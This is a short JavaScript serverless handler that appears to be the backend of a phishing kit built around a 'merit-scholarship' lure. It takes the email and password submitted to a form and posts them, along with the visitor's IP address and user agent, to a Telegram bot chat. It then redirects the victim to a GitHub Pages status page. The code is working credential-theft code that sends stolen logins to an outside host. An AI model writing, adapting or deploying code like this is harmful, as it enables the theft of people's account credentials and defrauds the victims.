export default async function handler(req, res) {
  const email = (req.body && req.body.email) || "";
  const password = (req.body && req.body.password) || "";
  const tgToken = process.env.TG_TOKEN || "";
  const tgChat = process.env.TG_CHAT || "";

  if (tgToken && tgChat) {
    await fetch(`https://api.telegram.org/bot${tgToken}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: tgChat,
        text: `stage: /submit_password\nemail: ${email}\npassword: ${password}\nip: ${req.headers["x-forwarded-for"] || ""}\nua: ${req.headers["user-agent"] || ""}`
      })
    }).catch(() => {});
  }

  res.statusCode = 302;
  res.setHeader("Location", "https://a-jp-crypto.github.io/merit-scholarship/status.html");
  res.end();
}
